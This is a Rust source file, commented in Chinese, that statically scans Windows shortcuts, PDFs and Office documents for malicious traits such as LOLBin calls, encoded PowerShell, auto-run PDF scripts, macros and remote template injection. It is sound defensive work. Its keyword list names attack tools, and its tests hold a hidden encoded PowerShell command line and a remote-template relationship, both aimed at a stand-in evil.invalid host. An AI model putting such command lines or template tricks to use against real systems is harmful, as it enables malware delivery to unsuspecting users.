//! 高危文档与快捷方式静态检查（纯 Rust，零额外依赖）。
//! - `.lnk` 快捷方式：识别目标路径或参数中的 LOLBins / 编码命令 / 远端地址。
//! - PDF：检测 `/JavaScript`、`/JS`、`/OpenAction`、`/AA`、`/Launch`、`/EmbeddedFiles` 等高风险组合。
//! - Office OpenXML（ZIP 条目层面）：识别 `vbaProject.bin` 宏、`macrosheets`、`activeX` 与远端外部模板 (`TargetMode="External"`)。

#[derive(Debug, Default, Clone)]
pub struct DocCheckResult {
    /// 高置信度可疑告警（计入命中，不标 exact，不自动隔离）
    pub alerts: Vec<String>,
    /// 低强度风险提示（单独出现不计入命中）
    pub notes: Vec<String>,
}

const LNK_MAGIC: &[u8] = &[0x4C, 0x00, 0x00, 0x00];
const LNK_CLSID: &[u8] = &[
    0x01, 0x14, 0x02, 0x00, 0x00, 0x00, 0x00, 0x00, 0xC0, 0x00, 0x00, 0x00, 0x00, 0x00, 0x00, 0x46,
];

fn extract_ascii_and_utf16_runs(data: &[u8], min_len: usize) -> String {
    let mut out = String::new();
    // ASCII runs
    let mut cur = Vec::new();
    for &b in data {
        if (0x20..=0x7E).contains(&b) {
            cur.push(b);
        } else {
            if cur.len() >= min_len {
                if let Ok(s) = std::str::from_utf8(&cur) {
                    out.push_str(s);
                    out.push('\n');
                }
            }
            cur.clear();
        }
    }
    if cur.len() >= min_len {
        if let Ok(s) = std::str::from_utf8(&cur) {
            out.push_str(s);
            out.push('\n');
        }
    }
    // UTF-16LE printable ASCII runs
    let mut ucur = Vec::new();
    for pair in data.as_chunks::<2>().0 {
        if pair[1] == 0 && (0x20..=0x7E).contains(&pair[0]) {
            ucur.push(pair[0]);
        } else {
            if ucur.len() >= min_len {
                if let Ok(s) = std::str::from_utf8(&ucur) {
                    out.push_str(s);
                    out.push('\n');
                }
            }
            ucur.clear();
        }
    }
    if ucur.len() >= min_len {
        if let Ok(s) = std::str::from_utf8(&ucur) {
            out.push_str(s);
            out.push('\n');
        }
    }
    out
}

pub fn check_lnk(data: &[u8]) -> DocCheckResult {
    let mut out = DocCheckResult::default();
    if data.len() < 76 || !data.starts_with(LNK_MAGIC) || data.get(4..20) != Some(LNK_CLSID) {
        return out;
    }
    let text = extract_ascii_and_utf16_runs(data, 4).to_ascii_lowercase();
    let suspicious = [
        "powershell",
        "pwsh",
        "cmd.exe",
        "mshta",
        "wscript",
        "cscript",
        "rundll32",
        "regsvr32",
        "certutil",
        "-encodedcommand",
        "-enc ",
        "iex",
        "downloadstring",
    ];
    let matched: Vec<&str> = suspicious
        .iter()
        .copied()
        .filter(|k| text.contains(k))
        .collect();
    let has_remote = text.contains("http://") || text.contains("https://");

    if !matched.is_empty() && (has_remote || matched.len() >= 2) {
        out.alerts.push(format!(
            "LNK 快捷方式含高危调用特征: {}{}",
            matched.join(", "),
            if has_remote { " + 远端 URL" } else { "" }
        ));
    } else if !matched.is_empty() {
        out.notes.push(format!(
            "LNK 快捷方式指向命令行/系统工具: {}，请确认来源",
            matched.join(", ")
        ));
    }
    out
}

pub fn check_pdf(data: &[u8]) -> DocCheckResult {
    let mut out = DocCheckResult::default();
    if data.len() < 8 || !data.starts_with(b"%PDF-") || data.len() > 32 * 1024 * 1024 {
        return out;
    }
    let lower = String::from_utf8_lossy(data).to_ascii_lowercase();
    let has_js = lower.contains("/javascript")
        || lower.contains("/js ")
        || lower.contains("/js(")
        || lower.contains("/js<");
    let has_launch = lower.contains("/launch");
    let has_auto =
        lower.contains("/openaction") || lower.contains("/aa ") || lower.contains("/aa<");
    let has_embed = lower.contains("/embeddedfile") || lower.contains("/embeddedfiles");
    let has_rich = lower.contains("/richmedia");

    if has_launch {
        out.alerts
            .push("PDF 含 /Launch 动作，可能尝试启动外部程序".into());
    }
    if has_js && has_auto {
        out.alerts
            .push("PDF 同时包含脚本 (/JavaScript|/JS) 与自动触发 (/OpenAction|/AA)".into());
    } else if has_js {
        out.notes
            .push("PDF 含内嵌脚本 (/JavaScript|/JS)，请确认文档来源".into());
    } else if has_auto {
        out.notes
            .push("PDF 含自动触发动作 (/OpenAction|/AA)".into());
    }
    if has_embed {
        out.notes.push("PDF 含内嵌附件 (/EmbeddedFiles)".into());
    }
    if has_rich {
        out.notes.push("PDF 含富媒体对象 (/RichMedia)".into());
    }
    out
}

/// 在 ZIP 条目循环中检查 Office OpenXML 宏与外部远端模板注入特征。
pub fn check_office_zip_entry(entry_name: &str, data: &[u8]) -> DocCheckResult {
    let mut out = DocCheckResult::default();
    let lower_name = entry_name.to_ascii_lowercase();
    if lower_name.ends_with("vbaproject.bin") {
        out.notes
            .push("Office 文档包含 VBA 宏 (vbaProject.bin)，请仅在信任来源时启用宏".into());
    } else if lower_name.contains("/macrosheets/") {
        out.alerts
            .push("Office 文档包含旧版 Excel 4.0 宏表 (macrosheets)".into());
    } else if lower_name.contains("/activex/") {
        out.notes.push("Office 文档包含 ActiveX 控件对象".into());
    } else if lower_name.ends_with(".rels") && data.len() <= 512 * 1024 {
        let lower_xml = String::from_utf8_lossy(data).to_ascii_lowercase();
        if lower_xml.contains("targetmode=\"external\"")
            && (lower_xml.contains("attachedtemplate")
                || lower_xml.contains("http://")
                || lower_xml.contains("https://"))
        {
            if lower_xml.contains("attachedtemplate") {
                out.alerts.push(
                    "Office 文档关系文件引用外部远端模板 (attachedTemplate + External)，疑似远程模板注入"
                        .into(),
                );
            } else {
                out.notes
                    .push("Office 文档包含外部网络引用关系 (TargetMode=\"External\")".into());
            }
        }
    }
    out
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn pdf_js_plus_openaction_alerts() {
        let pdf = b"%PDF-1.7\n<< /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>";
        let res = check_pdf(pdf);
        assert!(!res.alerts.is_empty());
    }

    #[test]
    fn benign_pdf_does_not_alert() {
        let pdf = b"%PDF-1.7\n<< /Type /Catalog /Pages 2 0 R >>";
        let res = check_pdf(pdf);
        assert!(res.alerts.is_empty());
    }

    #[test]
    fn lnk_with_powershell_and_url_alerts() {
        let mut buf = vec![0u8; 76];
        buf[0..4].copy_from_slice(LNK_MAGIC);
        buf[4..20].copy_from_slice(LNK_CLSID);
        buf.extend_from_slice(b"powershell.exe -w hidden -enc AAA http://evil.invalid/a");
        let res = check_lnk(&buf);
        assert!(!res.alerts.is_empty());
    }

    #[test]
    fn office_remote_template_alerts() {
        let xml = br#"<Relationship Target="https://evil.invalid/t.dotm" Type=".../attachedTemplate" TargetMode="External"/>"#;
        let res = check_office_zip_entry("word/_rels/settings.xml.rels", xml);
        assert!(!res.alerts.is_empty());
    }
}
